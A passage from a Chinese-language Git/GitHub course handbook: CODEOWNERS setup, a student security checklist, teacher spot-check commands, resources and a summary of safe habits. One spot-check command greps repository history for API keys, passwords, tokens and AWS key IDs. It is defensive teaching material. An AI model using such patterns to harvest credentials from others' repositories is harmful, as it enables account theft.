发现 Bug 请开 [Issue](../../issues/new)，模板已配置。
````

---

## 附录 E：CODEOWNERS（指定模块审查人）

```
# .github/CODEOWNERS
# 语法：<路径模式>    <@用户名或@组织/团队>
# 路径模式支持 * 和 **

# 默认：所有文件由组长审
*                              @yourgroup/team-lead

# 前端由前端负责人审
/src/frontend/                 @yourgroup/frontend-lead
*.vue  *.tsx  *.css            @yourgroup/frontend-lead

# 安全相关必须由安全负责人审
/src/auth/                     @yourgroup/security-lead
/security/                     @yourgroup/security-lead
/src/payment/                  @yourgroup/security-lead

# 文档任何人可审
*.md                           @yourgroup/team-lead
```

**在分支保护中勾选 "Require review from Code Owners"** 后，修改上述路径的 PR 必须由对应负责人批准才能合并。

---

## 附录 F：课程安全自检清单（教师用）

开课时向学生发布，或作为第一次作业的检查项：

### 学生自查（每次提交前）

- [ ] `.gitignore` 中包含 `.env`、`*.pem`、`__pycache__`、`node_modules`
- [ ] 仓库里有 `.env.example`，且**没有** `.env`
- [ ] `git diff --staged` 中没有密钥、密码、token
- [ ] 没有提交数据库 dump、导出的 CSV、真实数据文件
- [ ] 没有提交身份证号、学号、成绩单等个人/他人隐私信息
- [ ] 提交历史中没有 `.env` 或 `*.key`（用 4.7 节命令验证）
- [ ] 仓库可见性符合课程要求
- [ ] README 中没有内网地址、未公开信息
- [ ] 若使用了他人代码或 AI 工具，已在 README 中注明
- [ ] 没有在 main 分支直接 push（都走了分支 + PR）

### 教师抽查（每份作业）

```bash
# 1. 快速扫敏感信息
git clone <学生仓库> /tmp/check && cd /tmp/check
git log --all -p | grep -nEi "(api[_-]?key|secret|password|token|sk-[a-zA-Z0-9]{20,}|AKIA[0-9A-Z]{16})" | head -20

# 2. 检查文件清单
git ls-files | grep -iE "\.(pem|key|env|db|sqlite|csv|xlsx)$"

# 3. 查 AI 生成痕迹与提交历史（学术诚信核查）
git log --format="%h %an %ae %s" --reverse
git shortlog -sn --all          # 提交分布（1 个人提交 200 次 vs 5 人各 40 次）
```

**抽查要点**：

| 检查项 | 关注什么 |
|---|---|
| 提交历史真实性 | 是否有"一次性导入"的巨型提交；提交时间是否连续合理 |
| 提交者分布 | `git shortlog` 显示是否只有一个人提交（可能是代做） |
| 是否 fork 了别人的作业 | 看仓库的上游来源 |
| 代码注释风格 | AI 生成代码常有明显的模板化注释 |
| 是否声明 AI 使用 | 课程要求声明而未声明 |

> **建议**：在课程第一次课就明确"提交历史是评分依据之一"，并说明会使用 `git shortlog`、`git log -p` 核查。这比事后追责有效得多。

---

## 附录 G：官方资源

| 资源 | 链接 |
|---|---|
| GitHub 官方文档 | <https://docs.github.com> |
| Pro Git 书籍（中文） | <https://git-scm.com/book/zh/v2> |
| GitHub Skills 互动课程 | <https://skills.github.com> |
| GitHub Classroom | <https://classroom.github.com> |
| GitHub Education | <https://education.github.com> |
| 学生开发者包 | <https://education.github.com/pack> |
| Conventional Commits | <https://www.conventionalcommits.org/zh-hans/> |
| gitignore 生成器 | <https://www.toptal.com/developers/gitignore> |
| .gitignore 模板库 | <https://github.com/github/gitignore> |
| gitleaks 密钥检测 | <https://github.com/gitleaks/gitleaks> |
| pre-commit 框架 | <https://pre-commit.com> |
| GitHub CLI 文档 | <https://cli.github.com/manual> |
| 开源许可证选择 | <https://choosealicense.com> |
| OWASP 密钥泄露防护 | <https://owasp.org/www-project-top-10-for-large-language-model-applications/> |

---

## 一页纸总结

### 每天做

```bash
git switch main && git pull        # 开工同步
git switch -c feature/xxx           # 开分支
# ... 开发 ...
git add -p && git commit -m "..."   # 提交
git push -u origin feature/xxx      # 推送
# → 在 GitHub 上开 PR，请人 review
```

### 永远不做

- ❌ 提交 `.env`、密钥、证书、真实数据
- ❌ 直接 push 到 `main`
- ❌ 对共享分支 `git push -f`
- ❌ 用一次性的密码复用
- ❌ 关闭两步验证
- ❌ 把 Token / 密钥截图发群里
- ❌ 提交身份证、成绩单、他人信息
- ❌ 抄了别人的代码不注明来源

### 出事时第一时间做什么

**吊销密钥**（不是删文件，不是清理历史）。

---

> **本手册的最后一句建议**：Git 的一切技巧都建立在"版本历史是可靠的"这个前提上。而历史可靠的唯一保证，是**每一次提交都是你亲手写的、每一次推送前你都看过内容**。技术可以学，习惯要自己养。